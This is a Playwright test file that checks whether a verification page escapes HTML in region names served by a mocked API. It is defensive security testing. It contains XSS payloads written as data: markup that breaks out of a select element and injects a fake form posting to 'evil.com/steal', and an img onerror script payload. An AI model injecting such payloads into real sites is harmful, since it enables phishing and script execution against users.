import { test, expect } from '@playwright/test';
import { apiLogin } from './helpers.js';

test.describe('Verification form XSS protection', () => {
    test('region name with HTML payload is escaped and not injected', async ({ page }) => {
        // Mock regions API to return a region with HTML payload
        const maliciousName = '</option></select><form action="https://evil.com/steal">Fake Form</form><select><option>';

        await page.route('**/api/v1/regions', async (route) => {
            await route.fulfill({
                status: 200,
                contentType: 'application/json',
                body: JSON.stringify([
                    {
                        id: 'region-1',
                        name: maliciousName,
                        type: 'neighborhood',
                    },
                ]),
            });
        });

        // Login and navigate to verification page
        await apiLogin(page, 'judy@test.com');
        await page.goto('/verify');

        // Wait for the region select to load
        const regionSelect = page.locator('#region_id');
        await expect(regionSelect).toBeVisible();

        // Verify that the injected form does NOT exist
        await expect(page.locator('form[action="https://evil.com/steal"]')).not.toBeVisible();

        // Verify that the option text contains the raw malicious string, not interpreted as HTML
        const optionText = await page.locator('#region_id option:nth-child(2)').textContent();
        expect(optionText).toBe(`${maliciousName} (neighborhood)`);

        // Verify the select still has only 2 options (blank + our malicious region)
        const options = await page.locator('#region_id option').count();
        expect(options).toBe(2);
    });

    test('region name with special characters is properly escaped', async ({ page }) => {
        const specialName = 'Test < > & " \'';

        await page.route('**/api/v1/regions', async (route) => {
            await route.fulfill({
                status: 200,
                contentType: 'application/json',
                body: JSON.stringify([
                    {
                        id: 'region-2',
                        name: specialName,
                        type: 'city',
                    },
                ]),
            });
        });

        await apiLogin(page, 'judy@test.com');
        await page.goto('/verify');

        await expect(page.locator('#region_id')).toBeVisible();

        const optionText = await page.locator('#region_id option:nth-child(2)').textContent();
        expect(optionText).toBe(`${specialName} (city)`);
    });

    test('no injected elements exist in the form when regions have arbitrary tags', async ({ page }) => {
        const tagPayload = '<img src=x onerror=alert("xss")>';

        await page.route('**/api/v1/regions', async (route) => {
            await route.fulfill({
                status: 200,
                contentType: 'application/json',
                body: JSON.stringify([
                    {
                        id: 'region-3',
                        name: tagPayload,
                        type: 'block',
                    },
                ]),
            });
        });

        await apiLogin(page, 'judy@test.com');
        await page.goto('/verify');

        // Listen for console errors/alerts (should be none)
        const consoleMessages = [];
        page.on('console', msg => consoleMessages.push(msg));

        await expect(page.locator('#region_id')).toBeVisible();

        // Verify no images were injected
        await expect(page.locator('#region_id img')).not.toBeVisible();

        // Verify the option text contains the raw payload
        const optionText = await page.locator('#region_id option:nth-child(2)').textContent();
        expect(optionText).toContain(tagPayload);
    });
});
